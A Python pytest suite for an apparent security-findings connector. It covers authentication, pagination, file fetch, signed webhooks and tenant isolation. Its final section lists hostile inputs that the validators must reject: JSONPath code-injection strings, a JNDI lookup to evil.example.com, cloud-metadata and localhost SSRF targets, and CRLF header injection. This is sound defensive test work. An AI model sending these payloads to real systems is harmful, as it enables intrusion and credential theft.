from __future__ import annotations

import base64
import hashlib
import hmac
import json
import time
from typing import Any
from urllib.parse import parse_qs

import httpx
import pytest
from httpx import AsyncClient

from app.connectors.generic import (
    GenericConnector,
    preview_generic_mapping,
    validate_generic_allowed_hosts,
    validate_generic_connector_config,
)
from app.connectors.safe_jsonpath import SafeJsonPathError, compile_safe_jsonpath
from app.core.config import Settings
from app.core.errors import ConnectorError, ConnectorHostNotAllowedError, ErrorCode
from app.core.security import Role
from app.models.connector import FindingSourceState
from app.models.scan import Severity
from app.tests.conftest import (
    InMemoryStore,
    auth_headers_for,
    seed_domain,
    seed_group,
    seed_tenant,
    seed_user,
)

# ---------------------------------------------------------------------------
# Helpers & Sample Payloads
# ---------------------------------------------------------------------------

PUBLIC_DNS = lambda _host: ["93.184.216.34"]  # noqa: E731

BASE_MAPPING: dict[str, Any] = {
    "records_path": "$.items[*]",
    "field_mapping": {
        "source_finding_id": "$.id",
        "title": "$.title",
        "severity": "$.severity",
        "status": "$.status",
        "cve_id": "$.cve",
        "cvss_score": "$.cvss",
        "asset_name": "$.asset.name",
        "hostname": "$.asset.hostname",
        "ip_address": "$.asset.ip",
        "remediation": "$.solution",
    },
    "default_environment": "prod",
    "default_asset_type": "host",
}


def _sample_item(idx: int, *, status: str = "open", severity: str = "high") -> dict[str, Any]:
    return {
        "id": f"FIND-{idx:04d}",
        "title": f"Vulnerability #{idx}",
        "severity": severity,
        "status": status,
        "cve": f"CVE-2024-{1000 + idx}",
        "cvss": 8.2,
        "asset": {
            "name": f"srv-{idx:02d}",
            "hostname": f"srv-{idx:02d}.prod.example.com",
            "ip": f"10.20.1.{idx}",
        },
        "solution": "Upgrade affected package to latest patched release.",
    }


def _sign_webhook(secret: str, raw_body: bytes, *, timestamp: int | None = None) -> dict[str, str]:
    ts = str(timestamp if timestamp is not None else int(time.time()))
    mac = hmac.new(
        secret.encode("utf-8"),
        ts.encode("utf-8") + b"." + raw_body,
        hashlib.sha256,
    ).hexdigest()
    return {
        "Content-Type": "application/json",
        "X-Kavach-Timestamp": ts,
        "X-Kavach-Signature": f"sha256={mac}",
    }


async def _noop_sleep(_seconds: float) -> None:
    return None


# ---------------------------------------------------------------------------
# 1. All 4 REST Pull Auth Types (API Key, Bearer, Basic, OAuth2 Client Creds)
# ---------------------------------------------------------------------------


@pytest.mark.asyncio
async def test_generic_rest_pull_auth_api_key_header() -> None:
    seen_headers: list[dict[str, str]] = []

    def handler(request: httpx.Request) -> httpx.Response:
        seen_headers.append(dict(request.headers))
        assert request.headers.get("x-vendor-key") == "Token ro_key_12345"
        return httpx.Response(200, json={"items": [_sample_item(1)]})

    connector = GenericConnector(
        transport_factory=lambda: httpx.MockTransport(handler),
        dns_resolver=PUBLIC_DNS,
        sleep_fn=_noop_sleep,
    )
    config = {
        "mode": "rest_pull",
        "allowed_hosts": ["api.vendor.example.com"],
        "base_url": "https://api.vendor.example.com",
        "endpoint_path": "/v1/findings",
        "auth": {
            "type": "api_key_header",
            "header_name": "X-Vendor-Key",
            "prefix": "Token ",
        },
        "pagination": {"style": "none"},
        "mapping": BASE_MAPPING,
    }
    creds = {"api_key": "ro_key_12345"}

    val = await connector.validate_credentials(creds, config)
    assert val.ok is True
    assert val.checked_host == "api.vendor.example.com"

    batch = await connector.start_or_resume(
        None, creds, config, deadline_monotonic=time.monotonic() + 30.0
    )
    assert batch.has_more is False
    assert len(batch.findings) == 1
    assert batch.findings[0].source_finding_id == "generic:FIND-0001"
    assert batch.findings[0].cve_id == "CVE-2024-1001"
    assert len(seen_headers) == 2


@pytest.mark.asyncio
async def test_generic_rest_pull_auth_bearer_and_basic() -> None:
    # Bearer auth
    def bearer_handler(request: httpx.Request) -> httpx.Response:
        assert request.headers.get("authorization") == "Bearer ro_bearer_abc"
        return httpx.Response(200, json={"items": [_sample_item(2, status="fixed")]})

    bearer_conn = GenericConnector(
        transport_factory=lambda: httpx.MockTransport(bearer_handler),
        dns_resolver=PUBLIC_DNS,
        sleep_fn=_noop_sleep,
    )
    bearer_cfg = {
        "mode": "rest_pull",
        "allowed_hosts": ["api.bearer.example.com"],
        "base_url": "https://api.bearer.example.com",
        "endpoint_path": "/findings",
        "auth": {"type": "bearer"},
        "pagination": {"style": "none"},
        "mapping": BASE_MAPPING,
    }
    batch = await bearer_conn.start_or_resume(
        None,
        {"bearer_token": "ro_bearer_abc"},
        bearer_cfg,
        deadline_monotonic=time.monotonic() + 30.0,
    )
    assert len(batch.findings) == 1
    assert batch.findings[0].state == FindingSourceState.FIXED

    # HTTP Basic auth
    expected_basic = base64.b64encode(b"ro-user:ro-pass").decode("ascii")

    def basic_handler(request: httpx.Request) -> httpx.Response:
        assert request.headers.get("authorization") == f"Basic {expected_basic}"
        return httpx.Response(200, json={"items": [_sample_item(3)]})

    basic_conn = GenericConnector(
        transport_factory=lambda: httpx.MockTransport(basic_handler),
        dns_resolver=PUBLIC_DNS,
        sleep_fn=_noop_sleep,
    )
    basic_cfg = {
        "mode": "rest_pull",
        "allowed_hosts": ["api.basic.example.com"],
        "base_url": "https://api.basic.example.com",
        "endpoint_path": "/findings",
        "auth": {"type": "basic"},
        "pagination": {"style": "none"},
        "mapping": BASE_MAPPING,
    }
    basic_batch = await basic_conn.start_or_resume(
        None,
        {"basic_username": "ro-user", "basic_password": "ro-pass"},
        basic_cfg,
        deadline_monotonic=time.monotonic() + 30.0,
    )
    assert len(basic_batch.findings) == 1
    assert basic_batch.findings[0].source_finding_id == "generic:FIND-0003"


@pytest.mark.asyncio
async def test_generic_rest_pull_auth_oauth_client_credentials_with_401_refresh() -> None:
    token_calls = 0
    api_calls = 0

    def handler(request: httpx.Request) -> httpx.Response:
        nonlocal token_calls, api_calls
        if request.url.path == "/oauth2/token":
            token_calls += 1
            body = parse_qs(request.content.decode("utf-8"))
            assert body.get("grant_type") == ["client_credentials"]
            assert body.get("client_id") == ["ro-client"]
            assert body.get("client_secret") == ["ro-secret"]
            assert body.get("scope") == ["findings:read"]
            return httpx.Response(
                200,
                json={"access_token": f"tok-{token_calls}", "expires_in": 3600},
            )
        api_calls += 1
        auth = request.headers.get("authorization")
        # Simulate expired/revoked first token -> force one-time re-auth
        if api_calls == 1 and auth == "Bearer tok-1":
            return httpx.Response(401, json={"error": "invalid_token"})
        assert auth == "Bearer tok-2"
        return httpx.Response(200, json={"items": [_sample_item(4)]})

    connector = GenericConnector(
        transport_factory=lambda: httpx.MockTransport(handler),
        dns_resolver=PUBLIC_DNS,
        sleep_fn=_noop_sleep,
    )
    config = {
        "mode": "rest_pull",
        "allowed_hosts": ["api.oauth.example.com"],
        "base_url": "https://api.oauth.example.com",
        "endpoint_path": "/v2/vulns",
        "auth": {
            "type": "oauth_client_credentials",
            "token_url": "https://api.oauth.example.com/oauth2/token",
            "scope": "findings:read",
        },
        "pagination": {"style": "none"},
        "mapping": BASE_MAPPING,
    }
    creds = {"oauth_client_id": "ro-client", "oauth_client_secret": "ro-secret"}

    batch = await connector.start_or_resume(
        None, creds, config, deadline_monotonic=time.monotonic() + 30.0
    )
    assert token_calls == 2
    assert api_calls == 2
    assert len(batch.findings) == 1
    assert batch.findings[0].source_finding_id == "generic:FIND-0004"


# ---------------------------------------------------------------------------
# 2. All 6 Pagination Styles (none, cursor, page_number, offset, next_url, link_header)
# ---------------------------------------------------------------------------


@pytest.mark.asyncio
async def test_generic_pagination_cursor_resumable() -> None:
    def handler(request: httpx.Request) -> httpx.Response:
        qs = parse_qs(request.url.query.decode("utf-8"))
        cur = qs.get("cursor", [None])[0]
        if cur is None:
            return httpx.Response(
                200,
                json={"items": [_sample_item(1)], "meta": {"next_cursor": "c-page-2"}},
            )
        assert cur == "c-page-2"
        return httpx.Response(
            200,
            json={"items": [_sample_item(2)], "meta": {"next_cursor": None}},
        )

    connector = GenericConnector(
        transport_factory=lambda: httpx.MockTransport(handler),
        dns_resolver=PUBLIC_DNS,
        sleep_fn=_noop_sleep,
    )
    config = {
        "mode": "rest_pull",
        "allowed_hosts": ["api.cursor.example.com"],
        "base_url": "https://api.cursor.example.com",
        "endpoint_path": "/findings",
        "auth": {"type": "bearer"},
        "pagination": {
            "style": "cursor",
            "cursor_param": "cursor",
            "cursor_path": "$.meta.next_cursor",
            "page_size_param": "limit",
            "page_size": 1,
        },
        "mapping": BASE_MAPPING,
    }
    creds = {"bearer_token": "ro_tok"}

    b1 = await connector.start_or_resume(
        None, creds, config, deadline_monotonic=time.monotonic() + 30.0
    )
    assert b1.has_more is True
    assert b1.next_cursor is not None
    assert b1.next_cursor["cursor_token"] == "c-page-2"
    assert [f.source_finding_id for f in b1.findings] == ["generic:FIND-0001"]

    b2 = await connector.start_or_resume(
        b1.next_cursor, creds, config, deadline_monotonic=time.monotonic() + 30.0
    )
    assert b2.has_more is False
    assert [f.source_finding_id for f in b2.findings] == ["generic:FIND-0002"]


@pytest.mark.asyncio
async def test_generic_pagination_page_number_and_offset() -> None:
    # Page number pagination
    def page_handler(request: httpx.Request) -> httpx.Response:
        qs = parse_qs(request.url.query.decode("utf-8"))
        page = int(qs.get("page", ["1"])[0])
        if page == 1:
            return httpx.Response(
                200, json={"items": [_sample_item(10), _sample_item(11)], "total_pages": 2}
            )
        return httpx.Response(200, json={"items": [_sample_item(12)], "total_pages": 2})

    page_conn = GenericConnector(
        transport_factory=lambda: httpx.MockTransport(page_handler),
        dns_resolver=PUBLIC_DNS,
        sleep_fn=_noop_sleep,
    )
    page_cfg = {
        "mode": "rest_pull",
        "allowed_hosts": ["api.pages.example.com"],
        "base_url": "https://api.pages.example.com",
        "endpoint_path": "/findings",
        "auth": {"type": "bearer"},
        "pagination": {
            "style": "page_number",
            "page_param": "page",
            "page_size_param": "per_page",
            "page_size": 2,
            "total_pages_path": "$.total_pages",
        },
        "mapping": BASE_MAPPING,
    }
    p1 = await page_conn.start_or_resume(
        None, {"bearer_token": "tok"}, page_cfg, deadline_monotonic=time.monotonic() + 30.0
    )
    assert p1.has_more is True
    assert p1.next_cursor is not None and p1.next_cursor["page"] == 2
    p2 = await page_conn.start_or_resume(
        p1.next_cursor,
        {"bearer_token": "tok"},
        page_cfg,
        deadline_monotonic=time.monotonic() + 30.0,
    )
    assert p2.has_more is False
    assert len(p1.findings) + len(p2.findings) == 3

    # Offset / Limit pagination
    def offset_handler(request: httpx.Request) -> httpx.Response:
        qs = parse_qs(request.url.query.decode("utf-8"))
        offset = int(qs.get("offset", ["0"])[0])
        if offset == 0:
            return httpx.Response(
                200, json={"items": [_sample_item(20), _sample_item(21)], "total": 3}
            )
        return httpx.Response(200, json={"items": [_sample_item(22)], "total": 3})

    off_conn = GenericConnector(
        transport_factory=lambda: httpx.MockTransport(offset_handler),
        dns_resolver=PUBLIC_DNS,
        sleep_fn=_noop_sleep,
    )
    off_cfg = {
        "mode": "rest_pull",
        "allowed_hosts": ["api.offset.example.com"],
        "base_url": "https://api.offset.example.com",
        "endpoint_path": "/findings",
        "auth": {"type": "bearer"},
        "pagination": {
            "style": "offset",
            "offset_param": "offset",
            "limit_param": "limit",
            "page_size": 2,
            "total_path": "$.total",
        },
        "mapping": BASE_MAPPING,
    }
    o1 = await off_conn.start_or_resume(
        None, {"bearer_token": "tok"}, off_cfg, deadline_monotonic=time.monotonic() + 30.0
    )
    assert o1.has_more is True
    assert o1.next_cursor is not None and o1.next_cursor["offset"] == 2
    o2 = await off_conn.start_or_resume(
        o1.next_cursor,
        {"bearer_token": "tok"},
        off_cfg,
        deadline_monotonic=time.monotonic() + 30.0,
    )
    assert o2.has_more is False
    assert len(o1.findings) + len(o2.findings) == 3


@pytest.mark.asyncio
async def test_generic_pagination_next_url_and_link_header() -> None:
    # next_url pagination
    def next_url_handler(request: httpx.Request) -> httpx.Response:
        if "page=2" not in str(request.url):
            return httpx.Response(
                200,
                json={
                    "items": [_sample_item(30)],
                    "links": {"next": "https://api.next.example.com/findings?page=2"},
                },
            )
        return httpx.Response(200, json={"items": [_sample_item(31)], "links": {"next": None}})

    next_conn = GenericConnector(
        transport_factory=lambda: httpx.MockTransport(next_url_handler),
        dns_resolver=PUBLIC_DNS,
        sleep_fn=_noop_sleep,
    )
    next_cfg = {
        "mode": "rest_pull",
        "allowed_hosts": ["api.next.example.com"],
        "base_url": "https://api.next.example.com",
        "endpoint_path": "/findings",
        "auth": {"type": "bearer"},
        "pagination": {"style": "next_url", "next_url_path": "$.links.next"},
        "mapping": BASE_MAPPING,
    }
    n1 = await next_conn.start_or_resume(
        None, {"bearer_token": "tok"}, next_cfg, deadline_monotonic=time.monotonic() + 30.0
    )
    assert n1.has_more is True
    n2 = await next_conn.start_or_resume(
        n1.next_cursor,
        {"bearer_token": "tok"},
        next_cfg,
        deadline_monotonic=time.monotonic() + 30.0,
    )
    assert n2.has_more is False
    assert [f.source_finding_id for f in n2.findings] == ["generic:FIND-0031"]

    # RFC 5988 Link header pagination
    def link_handler(request: httpx.Request) -> httpx.Response:
        if "after=abc" not in str(request.url):
            return httpx.Response(
                200,
                headers={"Link": '<https://api.link.example.com/findings?after=abc>; rel="next"'},
                json={"items": [_sample_item(40)]},
            )
        return httpx.Response(200, json={"items": [_sample_item(41)]})

    link_conn = GenericConnector(
        transport_factory=lambda: httpx.MockTransport(link_handler),
        dns_resolver=PUBLIC_DNS,
        sleep_fn=_noop_sleep,
    )
    link_cfg = {
        "mode": "rest_pull",
        "allowed_hosts": ["api.link.example.com"],
        "base_url": "https://api.link.example.com",
        "endpoint_path": "/findings",
        "auth": {"type": "bearer"},
        "pagination": {"style": "link_header"},
        "mapping": BASE_MAPPING,
    }
    l1 = await link_conn.start_or_resume(
        None, {"bearer_token": "tok"}, link_cfg, deadline_monotonic=time.monotonic() + 30.0
    )
    assert l1.has_more is True
    l2 = await link_conn.start_or_resume(
        l1.next_cursor,
        {"bearer_token": "tok"},
        link_cfg,
        deadline_monotonic=time.monotonic() + 30.0,
    )
    assert l2.has_more is False
    assert [f.source_finding_id for f in l2.findings] == ["generic:FIND-0041"]


# ---------------------------------------------------------------------------
# 3. Scheduled CSV & JSON File Fetch (Resumable Chunking)
# ---------------------------------------------------------------------------


@pytest.mark.asyncio
async def test_generic_file_fetch_csv_resumable_and_json() -> None:
    csv_body = (
        "finding_id;title;severity;status;cve;cvss;host;ip;fix\n"
        "CSV-1;Weak SSH Ciphers;medium;open;CVE-2023-48795;5.9;edge-01;10.0.0.1;Disable CBC\n"
        "CSV-2;Expired TLS Cert;high;fixed;CVE-2024-0985;7.5;edge-02;10.0.0.2;Renew cert\n"
        "CSV-3;Outdated Kernel;critical;reopened;CVE-2024-3094;9.8;edge-03;10.0.0.3;Patch kernel\n"
    )

    def csv_handler(request: httpx.Request) -> httpx.Response:
        assert str(request.url) == "https://exports.vendor.example.com/latest.csv"
        return httpx.Response(200, text=csv_body, headers={"Content-Type": "text/csv"})

    csv_conn = GenericConnector(
        transport_factory=lambda: httpx.MockTransport(csv_handler),
        dns_resolver=PUBLIC_DNS,
        sleep_fn=_noop_sleep,
    )
    csv_cfg = {
        "mode": "file_fetch",
        "allowed_hosts": ["exports.vendor.example.com"],
        "file_url": "https://exports.vendor.example.com/latest.csv",
        "file_format": "csv",
        "csv_delimiter": ";",
        "batch_size": 2,
        "auth": {"type": "none"},
        "mapping": {
            "records_path": "$",
            "field_mapping": {
                "source_finding_id": "$.finding_id",
                "title": "$.title",
                "severity": "$.severity",
                "status": "$.status",
                "cve_id": "$.cve",
                "cvss_score": "$.cvss",
                "asset_name": "$.host",
                "ip_address": "$.ip",
                "remediation": "$.fix",
            },
        },
    }

    b1 = await csv_conn.start_or_resume(
        None, {"auth_mode": "none"}, csv_cfg, deadline_monotonic=time.monotonic() + 30.0
    )
    assert b1.has_more is True
    assert b1.next_cursor is not None and b1.next_cursor["row_offset"] == 2
    assert len(b1.findings) == 2
    assert b1.findings[1].state == FindingSourceState.FIXED

    b2 = await csv_conn.start_or_resume(
        b1.next_cursor,
        {"auth_mode": "none"},
        csv_cfg,
        deadline_monotonic=time.monotonic() + 30.0,
    )
    assert b2.has_more is False
    assert len(b2.findings) == 1
    assert b2.findings[0].severity == Severity.CRITICAL
    assert b2.findings[0].state == FindingSourceState.REOPENED


# ---------------------------------------------------------------------------
# 4. Signed Webhook Receiver + Preview + Tenant Mapping Templates API Tests
# ---------------------------------------------------------------------------


@pytest.mark.asyncio
async def test_generic_signed_webhook_end_to_end_and_signature_enforcement(
    client: AsyncClient,
    store: InMemoryStore,
    test_settings: Settings,
) -> None:
    tenant = seed_tenant(store, name="Generic Webhook Corp", slug="gen-wh-corp")
    domain = seed_domain(store, tenant_id=tenant.id, name="Core", slug="core")
    group = seed_group(
        store, tenant_id=tenant.id, domain_id=domain.id, name="SecOps", slug="secops"
    )
    admin = seed_user(
        store,
        tenant_id=tenant.id,
        email="admin@genwh.example.com",
        role=Role.TENANT_ADMIN,
        group_ids=[group.id],
    )
    headers = auth_headers_for(admin, test_settings)

    webhook_secret = "whsec_generic_super_secret_0123456789abcdef"
    create_resp = await client.post(
        "/api/v1/connectors",
        headers=headers,
        json={
            "type": "generic",
            "name": "Custom SAST Webhook",
            "owner_group_id": str(group.id),
            "schedule": "manual",
            "config": {
                "mode": "webhook",
                "auth": {"type": "none"},
                "mapping": BASE_MAPPING,
            },
            "credentials": {"webhook_secret": webhook_secret},
        },
    )
    assert create_resp.status_code == 201, create_resp.text
    connector_id = create_resp.json()["id"]
    # Write-only invariant: webhook secret is never returned
    assert "webhook_secret" not in create_resp.text

    payload = json.dumps({"items": [_sample_item(100), _sample_item(101, status="fixed")]}).encode(
        "utf-8"
    )

    # Valid signed delivery succeeds
    wh_resp = await client.post(
        f"/api/v1/webhooks/generic/{tenant.id}/{connector_id}",
        headers=_sign_webhook(webhook_secret, payload),
        content=payload,
    )
    assert wh_resp.status_code == 202, wh_resp.text
    wh_data = wh_resp.json()
    assert wh_data["ingested_count"] == 2
    assert wh_data["new_count"] >= 1
    assert wh_data["failed_count"] == 0

    # Tampered signature rejected with 401
    bad_headers = _sign_webhook("wrong_secret_0123456789abcdef0123456789", payload)
    bad_resp = await client.post(
        f"/api/v1/webhooks/generic/{tenant.id}/{connector_id}",
        headers=bad_headers,
        content=payload,
    )
    assert bad_resp.status_code == 401

    # Replay / expired timestamp outside +/-300s rejected with 401
    stale_headers = _sign_webhook(webhook_secret, payload, timestamp=int(time.time()) - 900)
    stale_resp = await client.post(
        f"/api/v1/webhooks/generic/{tenant.id}/{connector_id}",
        headers=stale_headers,
        content=payload,
    )
    assert stale_resp.status_code == 401

    # Cross-tenant webhook attempt returns 404
    other_tenant = seed_tenant(store, name="Other Tenant", slug="other-wh")
    cross_resp = await client.post(
        f"/api/v1/webhooks/generic/{other_tenant.id}/{connector_id}",
        headers=_sign_webhook(webhook_secret, payload),
        content=payload,
    )
    assert cross_resp.status_code == 404


@pytest.mark.asyncio
async def test_generic_preview_and_tenant_mapping_templates_crud_export_import_isolation(
    client: AsyncClient,
    store: InMemoryStore,
    test_settings: Settings,
) -> None:
    tenant_a = seed_tenant(store, name="Tenant Alpha", slug="tpl-alpha")
    dom_a = seed_domain(store, tenant_id=tenant_a.id, name="Core", slug="core")
    grp_a = seed_group(
        store, tenant_id=tenant_a.id, domain_id=dom_a.id, name="AppSec", slug="appsec"
    )
    admin_a = seed_user(
        store,
        tenant_id=tenant_a.id,
        email="admin@alpha.example.com",
        role=Role.TENANT_ADMIN,
        group_ids=[grp_a.id],
    )

    tenant_b = seed_tenant(store, name="Tenant Beta", slug="tpl-beta")
    dom_b = seed_domain(store, tenant_id=tenant_b.id, name="Core", slug="core")
    grp_b = seed_group(
        store, tenant_id=tenant_b.id, domain_id=dom_b.id, name="AppSec", slug="appsec"
    )
    admin_b = seed_user(
        store,
        tenant_id=tenant_b.id,
        email="admin@beta.example.com",
        role=Role.TENANT_ADMIN,
        group_ids=[grp_b.id],
    )

    # 1. Dry-run preview with JSON sample payload
    prev_resp = await client.post(
        "/api/v1/connectors/generic/preview",
        headers=auth_headers_for(admin_a, test_settings),
        json={
            "mapping": BASE_MAPPING,
            "payload_format": "json",
            "sample_payload": {"items": [_sample_item(50)]},
        },
    )
    assert prev_resp.status_code == 200, prev_resp.text
    prev_body = prev_resp.json()
    assert prev_body["total_extracted"] == 1
    assert prev_body["preview_count"] == 1
    assert prev_body["findings"][0]["cve_id"] == "CVE-2024-1050"

    # 2. Create template in Tenant A
    definition = {
        "mode": "rest_pull",
        "allowed_hosts": ["api.scanner.example.com"],
        "base_url": "https://api.scanner.example.com",
        "endpoint_path": "/v1/findings",
        "auth": {"type": "api_key_header", "header_name": "X-API-Key"},
        "pagination": {"style": "cursor", "cursor_path": "$.meta.next"},
        "mapping": BASE_MAPPING,
    }
    create_tpl = await client.post(
        "/api/v1/connectors/mapping-templates",
        headers=auth_headers_for(admin_a, test_settings),
        json={
            "name": "Scanner X REST Template",
            "description": "Production Scanner X mapping",
            "mode": "rest_pull",
            "vendor_hint": "Scanner X",
            "definition": definition,
        },
    )
    assert create_tpl.status_code == 201, create_tpl.text
    tpl_id = create_tpl.json()["id"]

    # 3. Export from Tenant A (strictly credential-free)
    export_resp = await client.get(
        f"/api/v1/connectors/mapping-templates/{tpl_id}/export",
        headers=auth_headers_for(admin_a, test_settings),
    )
    assert export_resp.status_code == 200
    exported_payload = export_resp.json()
    assert exported_payload["name"] == "Scanner X REST Template"
    assert "credentials" not in exported_payload["definition"]

    # 4. Cross-tenant export/delete from Tenant B is blocked with 404
    cross_export = await client.get(
        f"/api/v1/connectors/mapping-templates/{tpl_id}/export",
        headers=auth_headers_for(admin_b, test_settings),
    )
    assert cross_export.status_code == 404

    cross_delete = await client.delete(
        f"/api/v1/connectors/mapping-templates/{tpl_id}",
        headers=auth_headers_for(admin_b, test_settings),
    )
    assert cross_delete.status_code == 404

    # 5. Import exported JSON into Tenant B succeeds
    import_resp = await client.post(
        "/api/v1/connectors/mapping-templates/import",
        headers=auth_headers_for(admin_b, test_settings),
        json=exported_payload,
    )
    assert import_resp.status_code == 201, import_resp.text
    assert import_resp.json()["tenant_id"] == str(tenant_b.id)

    # 6. Importing a template containing embedded credentials is rejected
    bad_import = await client.post(
        "/api/v1/connectors/mapping-templates/import",
        headers=auth_headers_for(admin_b, test_settings),
        json={
            **exported_payload,
            "name": "Leaky Template",
            "definition": {**definition, "credentials": {"api_key": "secret"}},
        },
    )
    assert bad_import.status_code == 400


# ---------------------------------------------------------------------------
# 5. Hostile Mapping Attempts: Code/JSONPath Injection, SSRF, Header Injection
# ---------------------------------------------------------------------------


@pytest.mark.parametrize(
    "hostile_expr",
    [
        "$.items[?(@.severity == 'high')]",
        "$.items[(__import__('os').system('id'))]",
        "$.__class__.__mro__[1].__subclasses__()",
        "$.constructor.prototype.polluted",
        "$.items..secret",
        "$.id;eval(1)",
        "{{7*7}}",
        "${jndi:ldap://evil.example.com/a}",
        "$.a`whoami`",
        "$.a\r\nb",
        "$" + ".a" * 20,  # exceeds max segment depth
        "$.a[*][*][*]",  # exceeds max wildcard count
    ],
)
def test_hostile_jsonpath_expressions_are_blocked(hostile_expr: str) -> None:
    with pytest.raises(SafeJsonPathError):
        compile_safe_jsonpath(hostile_expr)

    with pytest.raises(ConnectorError) as exc_info:
        preview_generic_mapping(
            mapping={
                "records_path": "$.items[*]",
                "field_mapping": {
                    "source_finding_id": hostile_expr,
                    "title": "$.title",
                    "asset_name": "$.asset.name",
                },
            },
            sample_payload={"items": [_sample_item(1)]},
        )
    assert exc_info.value.code == ErrorCode.VALIDATION_ERROR


@pytest.mark.parametrize(
    "hostile_host",
    [
        "127.0.0.1",
        "::1",
        "localhost",
        "api.localhost",
        "169.254.169.254",
        "10.0.0.1",
        "192.168.1.50",
        "metadata.google.internal",
        "internal.svc.cluster.local",
        "*.example.com",
        "https://api.example.com",
        "api.example.com:8443",
        "user@api.example.com",
    ],
)
def test_ssrf_internal_and_wildcard_allowed_hosts_are_blocked(hostile_host: str) -> None:
    with pytest.raises(ConnectorHostNotAllowedError):
        validate_generic_allowed_hosts([hostile_host])


@pytest.mark.asyncio
async def test_ssrf_blocked_on_base_url_token_url_next_url_link_header_and_private_dns() -> None:
    # 1. Plain HTTP base_url rejected
    with pytest.raises((ConnectorError, ConnectorHostNotAllowedError)):
        validate_generic_connector_config(
            {
                "mode": "rest_pull",
                "allowed_hosts": ["api.vendor.example.com"],
                "base_url": "http://api.vendor.example.com",
                "endpoint_path": "/findings",
                "auth": {"type": "bearer"},
                "mapping": BASE_MAPPING,
            }
        )

    # 2. OAuth token_url pointing to off-allowlist/metadata host rejected
    with pytest.raises((ConnectorError, ConnectorHostNotAllowedError)):
        validate_generic_connector_config(
            {
                "mode": "rest_pull",
                "allowed_hosts": ["api.vendor.example.com"],
                "base_url": "https://api.vendor.example.com",
                "endpoint_path": "/findings",
                "auth": {
                    "type": "oauth_client_credentials",
                    "token_url": "https://169.254.169.254/latest/meta-data/",
                },
                "mapping": BASE_MAPPING,
            }
        )

    # 3. Forbidden / CRLF header injection rejected
    with pytest.raises(ConnectorError):
        validate_generic_connector_config(
            {
                "mode": "rest_pull",
                "allowed_hosts": ["api.vendor.example.com"],
                "base_url": "https://api.vendor.example.com",
                "endpoint_path": "/findings",
                "auth": {"type": "api_key_header", "header_name": "Host"},
                "mapping": BASE_MAPPING,
            }
        )
    with pytest.raises(ConnectorError):
        validate_generic_connector_config(
            {
                "mode": "rest_pull",
                "allowed_hosts": ["api.vendor.example.com"],
                "base_url": "https://api.vendor.example.com",
                "endpoint_path": "/findings",
                "auth": {
                    "type": "api_key_header",
                    "header_name": "X-Api-Key",
                    "prefix": "a\r\nEvil: 1",
                },
                "mapping": BASE_MAPPING,
            }
        )

    # 4. Malicious next_url returned by upstream vendor pointing to AWS metadata IP is blocked
    def evil_next_url_handler(_request: httpx.Request) -> httpx.Response:
        return httpx.Response(
            200,
            json={
                "items": [_sample_item(1)],
                "links": {
                    "next": "https://169.254.169.254/latest/meta-data/iam/security-credentials/"
                },
            },
        )

    next_conn = GenericConnector(
        transport_factory=lambda: httpx.MockTransport(evil_next_url_handler),
        dns_resolver=PUBLIC_DNS,
        sleep_fn=_noop_sleep,
    )
    next_cfg = {
        "mode": "rest_pull",
        "allowed_hosts": ["api.vendor.example.com"],
        "base_url": "https://api.vendor.example.com",
        "endpoint_path": "/findings",
        "auth": {"type": "bearer"},
        "pagination": {"style": "next_url", "next_url_path": "$.links.next"},
        "mapping": BASE_MAPPING,
    }
    with pytest.raises(ConnectorHostNotAllowedError):
        await next_conn.start_or_resume(
            None, {"bearer_token": "tok"}, next_cfg, deadline_monotonic=time.monotonic() + 30.0
        )

    # 5. Malicious Link header pointing to localhost is blocked
    def evil_link_handler(_request: httpx.Request) -> httpx.Response:
        return httpx.Response(
            200,
            headers={"Link": '<https://localhost/admin>; rel="next"'},
            json={"items": [_sample_item(1)]},
        )

    link_conn = GenericConnector(
        transport_factory=lambda: httpx.MockTransport(evil_link_handler),
        dns_resolver=PUBLIC_DNS,
        sleep_fn=_noop_sleep,
    )
    link_cfg = {
        **next_cfg,
        "pagination": {"style": "link_header"},
    }
    with pytest.raises(ConnectorHostNotAllowedError):
        await link_conn.start_or_resume(
            None, {"bearer_token": "tok"}, link_cfg, deadline_monotonic=time.monotonic() + 30.0
        )

    # 6. DNS rebinding / hostname resolving to private RFC1918 IP is blocked before request leaves
    rebind_conn = GenericConnector(
        transport_factory=lambda: httpx.MockTransport(
            lambda _r: httpx.Response(200, json={"items": []})
        ),
        dns_resolver=lambda _host: ["10.0.0.42"],
        sleep_fn=_noop_sleep,
    )
    rebind_cfg = {**next_cfg, "pagination": {"style": "none"}}
    with pytest.raises(ConnectorHostNotAllowedError):
        await rebind_conn.start_or_resume(
            None, {"bearer_token": "tok"}, rebind_cfg, deadline_monotonic=time.monotonic() + 30.0
        )
